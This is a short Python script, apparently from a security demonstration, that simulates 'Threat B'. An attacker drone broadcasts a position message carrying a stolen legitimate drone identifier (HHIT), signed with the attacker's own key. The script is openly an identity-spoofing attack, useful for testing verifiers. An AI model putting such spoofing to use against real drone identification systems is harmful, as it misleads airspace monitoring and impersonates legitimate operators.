import time, json
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import serialization, hashes

# Attacker signs with their OWN key
with open("attacker_private.pem", "rb") as f:
    private_key = serialization.load_pem_private_key(f.read(), password=None)

# But uses the legitimate drone's HHIT
with open("legitimate_hhit.txt") as f:
    hhit = f.read().strip()

message = json.dumps({
    "hhit":      hhit,
    "timestamp": time.time(),
    "lat":       48.8566,
    "lon":       2.3522,
    "alt":       120
}).encode()

signature = private_key.sign(message, ec.ECDSA(hashes.SHA256()))

broadcast = {
    "hhit":      hhit,
    "message":   message.hex(),
    "signature": signature.hex()
}

with open("broadcast.json", "w") as f:
    json.dump(broadcast, f)

print("=== ATTACKER DRONE BROADCAST (Threat B) ===")
print(f"HHIT stolen:  {hhit}")
print(f"Signed with:  attacker's own key")
print(f"Signature:    {signature.hex()[:32]}...")
print("Saved to broadcast.json")
